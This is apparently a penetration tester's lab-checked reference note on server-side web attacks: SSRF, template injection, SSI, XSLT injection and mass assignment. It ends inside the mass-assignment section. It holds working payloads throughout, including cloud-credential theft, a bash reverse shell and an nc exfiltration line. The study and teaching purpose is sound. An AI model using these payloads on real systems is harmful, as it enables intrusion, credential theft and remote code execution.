# Server-Side Attacks

#SSRF #SSTI #SSI #XSLT #MassAssignment #OpenRedirect #ServerSide #WebAppAttacks #RCE #LFI #InjectionAttacks #NodeJS #Nunjucks #Handlebars

## What is this?

Server-side attacks target the application/server itself rather than the client (contrast with XSS). This note covers four injection classes — **SSRF** (server coerced into making unauthorized requests), **SSTI** (attacker code runs inside a server-rendered template), **SSI Injection** (attacker directives run inside Apache/IIS server-side includes), and **XSLT Injection** (attacker XSL elements run inside an XML→output transform) — plus two request/binding abuses that ride the same server-side trust: **Mass Assignment** (auto-bound request params set fields you shouldn't control) and **Open Redirect** (user-controlled redirect target → phishing / OAuth code theft / SSRF filter bypass). The four injections can escalate to LFI or RCE depending on engine/library configuration. Pairs with [[File Inclusion]], [[Command Injection]], [[Web Attacks]].

> [!note] Protocol reference — the XML document model that XSLT transforms and XXE abuse: [[Standards & Protocols/XML|XML]].

> [!note] **Lab-checked 2026-12-21** on Kali: SSRF mock fetching via libcurl (loopback-filter bypasses, gopher across static curl 8.6 → 8.24, `dict://`); Jinja2 3.1.6, Twig 3.32, Nunjucks 3.2, Pug 3.0, EJS 7, Handlebars 4.7, Mustache 4.2, FreeMarker 2.3.34, Velocity 2.4.1; xsltproc (libxslt 1.1.45), JDK 25 XSLTC, Saxon-HE 12.5; Apache 2.4 mod_include; SSTImap vs a Flask app. Results quoted inline.

---

## Tools

| Tool | Use |
|---|---|
| `curl` / `Burp Suite` | Manual probing, Collaborator for OOB blind SSRF |
| `ffuf` | Port/endpoint fuzzing through an SSRF pivot |
| [Gopherus](https://github.com/tarunkant/Gopherus) | Generates `gopher://` payloads for MySQL, PostgreSQL, FastCGI, Redis, SMTP, Zabbix, memcache — requires Python 2 (not on Kali; use a `python:2.7` container) |
| [SSTImap](https://github.com/vladko312/SSTImap) | Maintained fork of `tplmap` — detects template engine, reads/writes files, drops an OS shell |
| [SSRFmap](https://github.com/swisskyrepo/SSRFmap) | Automates SSRF exploitation — internal port scan, cloud metadata fetch, fuzzing modules |
| `nc` | Confirm outbound SSRF connections (`nc -lnvp <port>`) |
| [interactsh](https://github.com/projectdiscovery/interactsh) | OOB DNS/HTTP catcher for blind SSRF/SSTI (`go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest`) |

---

## SSRF (Server-Side Request Forgery)

Any parameter where the server fetches a URL on your behalf (`dateserver=`, `url=`, `path=`, webhook fields, PDF/image-by-URL generators) is a candidate.

| Scheme | Effect |
|---|---|
| `http://` / `https://` | Normal request — reach internal endpoints, bypass WAFs/firewalls that only see the frontend |
| `file://` | Read local files (LFI) |
| `gopher://` | Send arbitrary raw bytes to a TCP socket — forge POST requests or speak to non-HTTP services (Redis, SMTP, MySQL) |

```mermaid
flowchart LR
    Atk["Attacker"] -->|"inject url= param<br/>http / file / gopher"| Srv["Vulnerable Server<br/>fetches the URL for you"]
    Srv -->|"server-side request<br/>from a trusted position"| Zone
    subgraph Zone["Reachable only from the server"]
        direction TB
        Meta["Cloud metadata<br/>169.254.169.254"]
        Intn["Internal apps / admin<br/>127.0.0.1 · 10.0.0.0/8"]
        Files["Local files<br/>file:///etc/passwd"]
        Svc["Non-HTTP services<br/>Redis / SMTP via gopher"]
    end
```

### Confirm

```bash
# Point the target parameter at your own listener
nc -lnvp 8001
curl -s "http://<TARGET_IP>:<PORT>/index.php" -d "dateserver=http://10.10.14.5:8001/ssrf&date=2024-01-01"
# A connection on your listener = confirmed SSRF

# Check whether the response is reflected (non-blind) or generic (blind)
curl -s "http://<TARGET_IP>:<PORT>/index.php" -d "dateserver=http://127.0.0.1/index.php&date=2024-01-01"
```

> [!note]
> If the coerced response body comes back to you, it's **non-blind** SSRF — full read access to whatever the server can reach. If you only get a generic success/failure message, it's **blind** — see below.

### Internal Port Scan

```bash
# Baseline a closed port's error string first, then filter it out
seq 1 10000 > ports.txt
ffuf -w ./ports.txt -u http://<TARGET_IP>/index.php -X POST \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "dateserver=http://127.0.0.1:FUZZ/&date=2024-01-01" \
  -fr "Failed to connect to"
```

### Cloud Metadata

If the vulnerable server runs on AWS/Azure/GCP, the instance metadata service is reachable at a well-known link-local IP — often with no auth:

```bash
# AWS IMDSv1 — no token/header required, easiest cloud target to hit through SSRF
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://169.254.169.254/latest/meta-data/&date=2024-01-01"
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://169.254.169.254/latest/meta-data/iam/security-credentials/&date=2024-01-01"
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>&date=2024-01-01"
# Returns AccessKeyId / SecretAccessKey / Token -> use directly with aws-cli

# AWS IMDSv2 — needs PUT /latest/api/token then an X-aws-ec2-metadata-token header; a GET-only SSRF
# gets 401 on v2-enforced instances. Empty/401 on AWS ≠ "not vulnerable" — report the SSRF, note v2.

# Azure IMDS — needs a "Metadata: true" header (SSRF pivot usually can't add headers)
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://169.254.169.254/metadata/instance?api-version=2021-02-01&date=2024-01-01"

# GCP metadata — needs a "Metadata-Flavor: Google" header (same caveat)
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://metadata.google.internal/computeMetadata/v1/&date=2024-01-01"
```

> [!tip]
> Azure/GCP require a custom header the vulnerable request usually can't forward through a simple URL-fetch SSRF — try anyway, but AWS IMDSv1 is the reliable win since it needs no headers at all.

### Accessing Restricted / Internal Endpoints

A vhost the server trusts (e.g. `dateserver.htb`) may 403/refuse direct access but be reachable through the SSRF pivot:

```bash
# Baseline the 404, then fuzz for hidden endpoints via the SSRF param
ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt \
  -u http://<TARGET_IP>/index.php -X POST \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "dateserver=http://dateserver.htb/FUZZ.php&date=2024-01-01" \
  -fr "Server at dateserver.htb Port 80"
```

### LFI via `file://`

```bash
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=file:///etc/passwd&date=2024-01-01"
```
Works wherever the fetcher is libcurl (PHP `curl_*`, many wrappers) or PHP's `file_get_contents`; Python `requests` refuses `file://` (no adapter), Java `URL` allows it.

### Filter / WAF Bypass

Blacklists on `127.0.0.1`/`localhost` are trivially bypassed with alternate representations of the same address:

```bash
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://2130706433/&date=2024-01-01"                # decimal
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://0177.0.0.1/&date=2024-01-01"                 # octal
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://0x7f000001/&date=2024-01-01"                 # hex
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://127.1/&date=2024-01-01"                      # short form
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://0/&date=2024-01-01"                          # 0 = this host on Linux
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://[::ffff:7f00:1]/&date=2024-01-01"            # IPv4-mapped IPv6
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://[::1]/&date=2024-01-01"                      # IPv6 loopback — only if the service listens on ::1
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://7f000001.nip.io/&date=2024-01-01"           # wildcard DNS → 127.0.0.1 (also 127-0-0-1.nip.io)
```
Lab: against a mock blocking the strings `127.0.0.1`/`localhost` (fetch via libcurl), decimal, octal, hex, `127.1`, `0`, `[::ffff:7f00:1]`, `7f000001.nip.io` and `127-0-0-1.nip.io` all reached the internal service; `[::1]` failed because the service listened on IPv4 only, and `127.0.0.1.nip.io` was blocked because it still *contains* `127.0.0.1`.

**Allowlist confusion** — these defeat "URL must contain / start with the allowed host" checks, not an IP blocklist. Combine them with an encoded IP, or the literal `127.0.0.1` in them still trips a blocklist:

```bash
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://allowed.com@2130706433/&date=2024-01-01"      # userinfo — host is what follows @
curl -s "http://<TARGET_IP>/index.php" --data-urlencode "dateserver=http://2130706433/#allowed.com" -d "date=2024-01-01"   # fragment
```

> [!tip]
> If a whitelist check runs before the fetch, host a 302 redirect on your own server pointing at the real internal target — some SSRF filters validate only the first-hop URL, not where the redirect actually lands.

**DNS rebinding** — some filters resolve the hostname once to check it against a blacklist, then resolve it *again* when actually fetching. Point a domain you control at a DNS server that returns different answers on successive queries (first the real, allowed IP; then `127.0.0.1`/internal target) so the check and the fetch see different addresses:

```bash
# 1u.ms rebinding name: make-<allowed-ip>-rebind-<internal-ip>-rr.1u.ms (dots or dashes in the IPs)
dig +short make-1.2.3.4-rebind-127.0.0.1-rr.1u.ms        # answers alternate between the two IPs
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://make-1.2.3.4-rebind-127.0.0.1-rr.1u.ms/&date=2024-01-01"
# Resolver caching means it's a race — repeat the request many times. (The older "make-<ip1>-<ip2>.1u.ms"
# form returns NOERROR with no answer — checked.)
```

> [!note]
> Rebinding only defeats filters that re-resolve DNS per-request rather than reusing the IP from the initial check — if the app resolves once and caches the IP, this won't work.

### SSRF via PDF / HTML-to-PDF Generators

A distinct surface: apps that render user-supplied or user-influenced HTML to PDF (wkhtmltopdf, headless Chrome/Puppeteer, Chromium print-to-PDF) will fetch anything referenced in that HTML server-side:

```html
<!-- Read local files -->
<iframe src="file:///etc/passwd" width="800" height="800"></iframe>

<!-- SSRF to internal services / cloud metadata -->
<img src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">
<iframe src="http://127.0.0.1:8080/admin"></iframe>

<!-- wkhtmltopdf specifically — local file read via --enable-local-file-access (often on by default in older versions) -->
<script>
  x=new XMLHttpRequest;
  x.open("GET","file:///etc/passwd",false);
  x.send();
  document.write(x.responseText);
</script>
```

> [!tip]
> Look for "export to PDF", "generate invoice", "print preview" features — anywhere user input (name, address, comments) ends up in a server-rendered document is a candidate.

### Gopher — Raw TCP / POST Requests

`http://` only gets you GET requests. `gopher://` sends arbitrary bytes to a TCP socket, letting you forge a POST or speak to non-HTTP internal services.

```bash
# Manually: build the raw HTTP request, URL-encode spaces (%20) and CRLF (%0D%0A),
# prefix with gopher://host:port/_
gopher://dateserver.htb:80/_POST%20/admin.php%20HTTP%2F1.1%0D%0AHost:%20dateserver.htb%0D%0AContent-Length:%2013%0D%0AContent-Type:%20application/x-www-form-urlencoded%0D%0A%0D%0Aadminpw%3Dadmin
```

> [!warning]
> The gopher URL itself sits inside a POST parameter that's already URL-encoded — you must URL-encode the **entire gopher URL a second time** before sending (curl's `--data-urlencode "dateserver=$GOPHER"` does it for you), or the server-side decode turns `%0D%0A` into raw CRLF and the fetch fails.

> [!important] **libcurl ≥ 8.22 refuses CR/LF in gopher selectors** (`Bad gopher selector, CR or LF not allowed`). Lab-bisected with static curl builds: the multi-line POST above reached the internal service on **8.6.0, 8.14.0, 8.18.0, 8.21.0** and was refused on **8.22.0, 8.23.0, 8.24.0**. So gopher-forged POSTs, and the multi-line Redis/MySQL/SMTP payloads Gopherus emits, only work when the *target's* libcurl is older than 8.22. On a newer target you still get **one line per request**:
> - `gopher://host:port/_SINGLE%20LINE` — curl appends CRLF (verified on 8.24)
> - `dict://host:port/CONFIG%20SET%20dir%20/tmp` — sends `CLIENT libcurl…`, your line, `QUIT` (verified). Enough for Redis inline commands one at a time; not for an HTTP POST.

```bash
# Automate payload generation instead of building gopher URLs by hand (needs python2.7)
git clone https://github.com/tarunkant/Gopherus && cd Gopherus
python2.7 gopherus.py --exploit mysql        # or: postgresql, fastcgi, redis, smtp, zabbix, phpmemcache, ...
```

### Blind SSRF

No reflected response. Confirm out-of-band first — it doesn't depend on the app's response body at all:

```bash
interactsh-client          # default public servers (oast.fun/.pro/.live/…); prints your unique <id>.oast.xx host
curl -s "http://<TARGET_IP>/index.php" -d "dateserver=http://<id>.oast.fun/&date=2024-01-01"
# DNS/HTTP hit in the interactsh log = confirmed blind SSRF (DNS-only hit = egress filtered but resolution works)
```

If outbound DNS/HTTP is firewalled, fall back to differential behavior (error message A vs error message B) to still port-scan or enumerate files:

```bash
# Closed port / nonexistent file -> "Something went wrong!"
# Open port / existing file      -> different generic message (e.g. "date unavailable")
# Diff the two response bodies/sizes across your fuzz list — same technique as above,
# just filtering on the blind app's two possible outputs instead of a reflected error string
```

> [!note]
> Blind SSRF can't exfiltrate data directly, but differential responses still let you fingerprint open ports and existing files — useful recon even without RCE.

---

## SSTI (Server-Side Template Injection)

Occurs when user input lands in the **template string** itself (not just the values passed to it) before rendering.

> [!tip] **An XSS in an auto-escaping engine is an SSTI tell — chase it.** Jinja2 (and Twig, Django, etc.) HTML-escape output *by default*, so if your `<b>x</b>` renders **unescaped**, only three things explain it: (1) the template applied `|safe`, (2) it's inside `{% autoescape false %}`, or (3) **your input is concatenated into the template source** — which is SSTI. `{{7*7}}` separates #3 from #1/#2 in a single request. Don't file the unescaped output as "just XSS" and move on; the reflected-XSS and the SSTI are the *same* root cause (input treated as template, not data), and the SSTI is the one that gives RCE.

### Confirm + Fingerprint Engine

```bash
# Polyglot — breaks syntax across nearly every engine, provokes a 500 if vulnerable
# (lab: Jinja2 raised TemplateSyntaxError "unexpected '<'")
${{<%[%'"}}%\.

# Fingerprint decision tree — step 1, then branch on result
{{7*7}}
#  -> renders as 49?  yes: engine uses {{ }} syntax (Jinja2 or Twig) -> go to step 2
#                     no:  try ${7*7} instead (Freemarker/Mako use ${ } syntax)

{{7*'7'}}   # step 2 (only if {{7*7}} rendered) — Jinja2 -> 7777777   |   Twig -> 49
```

```mermaid
flowchart TD
    P["Inject {{7*7}}"] --> Q{"Renders as 49?"}
    Q -->|"No"| F["Try the other delimiters:<br/>${7*7} · #{7*7} · &lt;%= 7*7 %&gt;"]
    F --> G{"Which one renders 49?"}
    G -->|"dollar-brace"| FM["Freemarker / Mako"]
    G -->|"hash-brace"| PUG["Pug (Node)"]
    G -->|"angle-percent"| EJS["EJS / Underscore (Node)<br/>or ERB (Ruby)"]
    G -->|"none — error or empty"| HB["Handlebars (parse error on 7*7)<br/>Mustache (renders empty)"]
    G -->|"nothing at all"| NV["Not SSTI"]
    Q -->|"Yes"| R["Inject {{7*'7'}}"]
    R --> S{"Result"}
    S -->|"7777777"| Jinja["Jinja2 (Python)"]
    S -->|"49"| AMB["Twig (PHP) OR Nunjucks (Node)"]
    AMB --> T{"Does the range global resolve?"}
    T -->|"Yes"| NUN["Nunjucks (Node)"]
    T -->|"No"| TW["Twig (PHP)"]
```

> [!warning] **Two traps in the classic `{{7*7}}` → `{{7*'7'}}` tree.** (1) `7*'7'` is **49 in both Twig and Nunjucks** — PHP and JS both coerce the string to a number, while only Python repeats it. So a `49` does *not* mean Twig; it means "PHP or Node," and sending Nunjucks down a PHP gadget path wastes the engagement. Discriminate with `{{range}}`, a Nunjucks-only global. (2) **Handlebars and Mustache are logic-less** — no arithmetic. Lab: **Mustache** renders `{{7*7}}` as **empty** (looks exactly like "not vulnerable"); **Handlebars** throws a **parse error** (`Parse error on line 1`) — a 500 or stack trace, not empty. Probe with `{{this}}` (Handlebars → `[object Object]`) / `{{.}}` (Mustache): reflection confirms a mustache-family engine. (3) `{{range}}` is **not** Nunjucks-only — Jinja2 also has it (renders `<class 'range'>`) — but by the time you use it, `7*'7'` has already ruled Jinja2 out; within the `49` branch it splits cleanly: **Nunjucks prints the function source, Twig 3.32 renders empty** (both lab-verified).

> [!tip]
> Test everywhere the value ends up rendered, not just URL/form params — headers (`User-Agent`, `Referer`), cookies, and JSON body fields all get run through the same template engine in plenty of apps.

### Jinja2 (Python — Flask/Django)

```jinja2
{{ config.items() }}
{{ self.__init__.__globals__.__builtins__ }}
{{ self.__init__.__globals__.__builtins__.open("/etc/passwd").read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}

# lipsum reaches os directly — shortest reliable gadget, works when self/config are filtered:
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ lipsum.__globals__.os.popen("bash -c 'bash -i >& /dev/tcp/10.10.14.5/9001 0>&1'").read() }}
```
Lab (Jinja2 3.1.6): the `self.__init__.__globals__.__builtins__` read/`__import__` gadgets and both `lipsum` forms executed. `config` exists only under Flask (`render_template_string`), not plain Jinja2.

### Twig (PHP — Symfony)

```twig
{{ _self }}
{{ "/etc/passwd"|file_excerpt(1,-1) }}      {# Symfony only — core Twig: "Unknown file_excerpt filter" #}
{{ ['id'] | filter('system') }}
{{ ['id'] | map('system') }}               {# same idea via map #}
```
Lab (Twig 3.32.1, no sandbox): `filter('system')` and `map('system')` both returned `id` output (plus a PHP warning). In **sandbox mode** Twig only accepts closures there — a string callable is refused.

> [!note]
> `file_excerpt` is a Symfony-added Twig filter, not core Twig — core Twig has no built-in file-read primitive.

### Freemarker (Java)

```java
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```
Lab (FreeMarker 2.3.34, default `Configuration`): ran `id`. Blocked when the app sets `new_builtin_class_resolver` to `safer`/`allows_nothing` — then try `?api` / object-wrapper gadgets from PayloadsAllTheThings. Confirm FreeMarker with `${7*7}` → 49; `${7*'7'}` is a **parse error** there, not a number.

### Velocity (Java — Confluence/Jira)

The classic payload below needs **`$class`** — Velocity Tools' `ClassTool` — in the template context (Confluence/Jira-style apps put tools there). On a plain Velocity engine it renders literally (lab: `$ex.waitFor()` came back as text). The core-only version needs nothing in the context:

```java
## Core Velocity (lab: Velocity 2.4.1 default engine — returned id output)
#set($s='')#set($rt=$s.getClass().forName('java.lang.Runtime'))#set($p=$rt.getRuntime().exec('id'))$p.waitFor()#set($in=$p.getInputStream())#set($c=$s.getClass().forName('java.lang.Character'))#foreach($i in [1..$in.available()])$s.valueOf($c.toChars($in.read()))#end
```

```java
## With Velocity Tools' $class in context (lab: worked once ClassTool was added)
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

### Smarty (PHP) & ERB (Ruby) — the other two you'll hit often

```smarty
{* Smarty (PHP) — {$s} is the confirm; modern Smarty sandboxes {php} so use the static call *}
{$smarty.version}
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php system($_GET[0]); ?>",self::clearConfig())}
{system('id')}                      {* older/unsandboxed Smarty *}
```

```erb
<%# ERB (Ruby — Rails views, Puppet). Confirm with <%= 7*7 %> → 49 %>
<%= system('id') %>
<%= `id` %>
<%= IO.popen('id').read %>
```

> [!note] No `{{ }}`/`${ }` and the confirm probes fail? Try **`<%= %>`** (ERB/Ruby) and **`{ }`** (Smarty) — the two syntaxes the fingerprint tree above doesn't branch to.

### Node.js Engines (Nunjucks, Pug, EJS, Handlebars)

Node is one of the most common stacks and had no path through the tree above. Delimiters first — these decide which probe even fires (from PayloadsAllTheThings' JavaScript SSTI reference):

| Engine | Delimiter | Evaluates expressions? |
|---|---|---|
| Nunjucks, TwigJS, HoganJS, VueJS | `{{ }}` | **Yes** — Nunjucks is the Jinja2-alike and the usual win |
| Handlebars, MustacheJS | `{{ }}` | **No** — logic-less; `{{7*7}}` renders empty |
| EJS, UnderscoreJS | `<% %>` | Yes (`<%= 7*7 %>`) |
| Pug | `#{ }` | Yes (`#{7*7}`) |
| DotJS, Lodash | `{{= }}` | Yes |
| DustJS | `{ }` | Yes |

Once you know the delimiter, the payload is the same everywhere — get `child_process` from `process`. Wrap it in whichever tag the engine uses:

```javascript
// Primary — Node ≥ 20.16 / 22.3: works in CommonJS AND ES-module apps
process.getBuiltinModule("child_process").execSync("id").toString()
// Fallback for older Node — CommonJS only: process.mainModule is UNDEFINED when the app is an ES module
global.process.mainModule.require("child_process").execSync("id").toString()
```
Lab (Node 22): in a CommonJS host both worked; in an ESM host every `mainModule` payload failed (Nunjucks, Pug, EJS) and every `getBuiltinModule` one worked. Modern Express/Next apps are increasingly ESM — lead with `getBuiltinModule`.

```bash
# Nunjucks — no direct global access, so pivot through a constructor
{{range.constructor("return process.getBuiltinModule('child_process').execSync('id')")()}}

# Pug — there is NO `root` in Pug scope (the old #{root.process…} payload errors: "reading 'process'"); use global
#{global.process.getBuiltinModule('child_process').execSync('id')}

# EJS / Underscore
<%= process.getBuiltinModule("child_process").execSync("id") %>
```
All three lab-verified (Nunjucks 3.2.4, Pug 3.0.4, EJS 7.0.2).

```javascript
// Blind / no output? Same three shapes as the rest of the note:
// time-based
process.getBuiltinModule("child_process").execSync("id && sleep 5").toString()
// out-of-band
process.getBuiltinModule("child_process").execSync("id | nc <ATTACKER_IP> 9001").toString()
```

> [!warning] **Handlebars RCE is version-bound, unlike the others.** The well-known `{{#with "s" as |string|}}…` chain was fixed in [GHSA-q42p-pg8m-cqh6](https://github.com/advisories/GHSA-q42p-pg8m-cqh6) and only lands on `< 3.0.7`, `>= 4.0.0 < 4.0.14`, or `>= 4.1.0 < 4.1.2`. On a patched Handlebars, template injection is still an information-disclosure/template-logic issue but **not** an RCE — check the version before promising a shell in a report.

> [!note] `<%= %>` is shared by **EJS/Underscore (Node)** and **ERB (Ruby)** — see the **Smarty & ERB** section above. Tell them apart by what resolves: `<%= 7*7 %>` works in both, but `<%= global.process %>` only answers on Node, and `<%= RUBY_VERSION %>` only on Ruby.

### SSTImap (Automation)

```bash
git clone https://github.com/vladko312/SSTImap && cd SSTImap
python3 -m venv .venv && .venv/bin/pip install -r requirements.txt     # (Kali: no global pip installs)

.venv/bin/python sstimap.py -u "http://<TARGET_IP>/index.php?name=test"                          # detect engine + capabilities
.venv/bin/python sstimap.py -u "http://<TARGET_IP>/index.php?name=test" -D '/etc/passwd' './passwd'  # download file
.venv/bin/python sstimap.py -u "http://<TARGET_IP>/index.php?name=test" -S id                     # run one command
.venv/bin/python sstimap.py -u "http://<TARGET_IP>/index.php?name=test" --os-shell                # interactive shell (-s)
# POST body: -d 'name=test' (mark the point with * if several params); force an engine with -e Jinja2
```
Lab: against a Flask `render_template_string` app, detection reported `Engine: Jinja2 — Shell command execution: ok, File read: ok`, and `-S id` returned the output.

> [!tip]
> For the remaining engines (Thymeleaf, Dust, Hogan, etc.), the identification/exploitation logic is the same — only the syntax changes. Check the PayloadsAllTheThings SSTI cheat sheet for the specific engine's RCE gadget.

---

## SSI Injection (Server-Side Includes)

Apache/IIS directive syntax embedded in HTML, commonly on `.shtml`/`.shtm`/`.stm` (but can be enabled on any extension — don't rule SSI out just because the extension looks ordinary).

| Directive | Purpose |
|---|---|
| `printenv` | Dump environment variables |
| `config errmsg="..."` | Change the SSI error message |
| `echo var="X"` | Print a variable (`DOCUMENT_NAME`, `DOCUMENT_URI`, `LAST_MODIFIED`, `DATE_LOCAL`) |
| `exec cmd="..."` | Execute a shell command — direct RCE |
| `include virtual="..."` | Include another file (web root only) |

```
<!--#printenv -->
<!--#exec cmd="id" -->
```

> [!note] **`exec` needs more than SSI being on.** Lab (Apache 2.4): with `Options +Includes` and mod_include alone, `exec` failed (`AH01371: unknown directive "exec"`) — Apache 2.4 gets `exec` from **mod_cgi/mod_cgid**; with mod_cgi loaded it returned `id`. With `Options +IncludesNOEXEC` it's refused (`AH01228: exec used but not allowed`) even with mod_cgi. `printenv`/`echo` worked in every case — so a working `printenv` with a failing `exec` means SSI is live but `exec` is off: pivot to `include virtual=` and the info leaks.

Occurs wherever user input is written into a file the server later serves as SSI (file upload into web root, user input echoed into a stored `.shtml` page).

### Confirm + Exploit

```bash
# Submit as the vulnerable field (e.g. a "name" that gets stored/reflected into an .shtml page)
<!--#printenv -->
<!--#exec cmd="id" -->
```

### Injection via HTTP Headers (Log Poisoning)

A second-order vector: if request headers get logged and an admin panel later serves those logs as `.shtml`/SSI-enabled content, you don't need a form field at all:

```bash
curl -s "http://<TARGET_IP>/" -A '<!--#exec cmd="id" -->'
curl -s "http://<TARGET_IP>/" -H 'Referer: <!--#exec cmd="id" -->'
```

> [!note]
> This fires when the log viewer is opened, not in this response — look for an admin/log-viewer page and confirm it actually parses SSI before relying on this path.

---

## XSLT Injection

Occurs when user input is inserted into XSL data before the XSLT processor transforms it, letting an attacker inject additional `<xsl:*>` elements that execute during output generation.

### Confirm

```bash
# Inject a broken tag to provoke a transform error
<
```

### Information Disclosure

```xml
Version: <xsl:value-of select="system-property('xsl:version')" />
Vendor: <xsl:value-of select="system-property('xsl:vendor')" />
Vendor URL: <xsl:value-of select="system-property('xsl:vendor-url')" />
Product Name: <xsl:value-of select="system-property('xsl:product-name')" />
Product Version: <xsl:value-of select="system-property('xsl:product-version')" />
```

### LFI / SSRF

```xml
<!-- document() — core XSLT 1.0, but it PARSES the target as XML. A non-XML file fails:
     lab (libxslt): document('/etc/passwd') → "parser error : Start tag expected" — though the error
     echoes the file's FIRST LINE (root:x:0:0:…), so a verbose error page still leaks something. -->
<xsl:copy-of select="document('/etc/passwd')" />
<!-- Aim it at XML files instead — configs, web.xml, *.config, pom.xml, .NET appsettings are often XML: -->
<xsl:value-of select="document('/var/www/app/config.xml')//db/@pass" />

<!-- document() over HTTP = SSRF — but only where the XML stack still fetches URLs.
     Lab: worked on JDK 25 XSLTC and Saxon-HE 12.5; FAILED on libxslt with libxml2 2.15
     ("failed to load external entity") — recent libxml2 dropped built-in HTTP. -->
<xsl:copy-of select="document('http://169.254.169.254/latest/meta-data/')" />

<!-- XSLT 2.0+ only (Saxon) — reads ANY text file, no XML requirement. Lab: Saxon read /etc/hostname;
     libxslt → "Unregistered function"; JDK XSLTC → type error -->
<xsl:value-of select="unparsed-text('/etc/passwd', 'utf-8')" />

<!-- libxslt with PHP functions enabled — works on XSLT 1.0 too -->
<xsl:value-of select="php:function('file_get_contents','/etc/passwd')" />
```

> [!tip]
> Fingerprint first (`system-property('xsl:vendor')` — lab: `libxslt`, `Saxonica`, and `Apache Software Foundation (Xalan XSLTC)` for the JDK built-in), then pick: Saxon → `unparsed-text()` for any file; libxslt/Xalan → `document()` on XML files; PHP with `registerPHPFunctions()` → `php:function()`.

### RCE

```xml
<!-- PHP / libxslt -->
<xsl:value-of select="php:function('system','id')" />
```

```xml
<!-- Java / Xalan — extension-function namespaces bound to arbitrary classes -->
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"
  xmlns:ob="http://xml.apache.org/xalan/java/java.lang.Object">
  <xsl:template match="/">
    <xsl:variable name="rtobject" select="rt:getRuntime()"/>
    <xsl:variable name="process" select="rt:exec($rtobject,'id')"/>
    <xsl:value-of select="ob:toString($process)"/>
  </xsl:template>
</xsl:stylesheet>
```

```xml
<!-- .NET / System.Xml.Xsl.XslCompiledTransform — inline C#/JScript via msxsl:script -->
<xsl:stylesheet version="1.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:msxsl="urn:schemas-microsoft-com:xslt"
  xmlns:user="placeholder">
  <msxsl:script language="C#" implements-prefix="user">
    public string xml() {
      System.Diagnostics.Process.Start("cmd.exe", "/c calc.exe");
      return "pwned";
    }
  </msxsl:script>
  <xsl:template match="/">
    <xsl:value-of select="user:xml()"/>
  </xsl:template>
</xsl:stylesheet>
```

> [!note]
> `msxsl:script` only executes under `XslCompiledTransform` with scripting explicitly enabled (`XsltSettings.TrustedXslt` / `EnableScript`) — disabled by default since .NET Framework 4.5.2. Xalan's Java extension functions require the app not to have locked down `FEATURE_SECURE_PROCESSING` on the `TransformerFactory` — and on **current JDKs the built-in processor refuses them by default**. Lab (JDK 25, default `TransformerFactory`): the payload above failed with *"Use of the extension function … is not allowed when extension functions are disabled … set 'jdk.xml.enableExtensionFunctions' to 'true'"*; with `-Djdk.xml.enableExtensionFunctions=true` it ran the command. Apps bundling standalone **Xalan-J**, or older JDKs, are the realistic targets. Saxon-HE has no Java extension functions at all (stylesheet compile error).

---

## Mass Assignment

Frameworks that auto-bind request parameters to object properties may allow setting fields that weren't intended to be user-controlled (role, admin flag, price, balance).

### Identify

```bash
# Register/update requests — look for what fields the app accepts
# If API returns more fields than the form shows → test setting them

# Example: register endpoint takes {"username":"x","password":"y"}
# API returns: {"id":5,"username":"x","isAdmin":false,"role":"user"}
# Try submitting isAdmin/role in the registration request

# Test fields from API responses that the form doesn't expose
curl -s -X POST "http://<TARGET_IP>/api/register" -H "Content-Type: application/json" -d '{"username":"attacker","password":"P@ssw0rd","role":"admin"}'

curl -s -X POST "http://<TARGET_IP>/api/register" -H "Content-Type: application/json" -d '{"username":"attacker","password":"P@ssw0rd","isAdmin":true}'

# Profile update — escalate role
curl -s -X PUT "http://<TARGET_IP>/api/profile" -H "Authorization: Bearer <token>" -H "Content-Type: application/json" -d '{"username":"user","email":"x@x.com","role":"admin","balance":999999}'

# Check JSON vs form body — frameworks may handle differently
curl -s -X POST "http://<TARGET_IP>/checkout" -H "Content-Type: application/x-www-form-urlencoded" -d "product_id=1&qty=1&price=0.01"
```

### Framework-Specific Notes

```bash
# Ruby on Rails — mass assignment happens when params AREN'T filtered
# Strong params STRIP non-permitted keys, so adding user[admin]=true to a proper
# permit(:username, :email) does NOTHING. It's exploitable only when the controller
# skips strong params, uses params.require(:user).permit! (permit everything), or a
# legacy attr_accessible/attr_protected misconfig — THEN user[admin]=true binds.

# Laravel/PHP — $fillable vs $guarded
# If $guarded = [] → all fields bindable

# Django — ModelForm with fields = "__all__" (a ModelForm with neither fields nor exclude
#   raises ImproperlyConfigured since Django 1.8); DRF ModelSerializer with fields = "__all__"
# Spring — @ModelAttribute binds all matching fields

# Node/Express — req.body spread into DB update
# PUT /api/user → {...req.body} → includes any field in body

# Enumerate object properties from GET response, then add them to POST/PUT
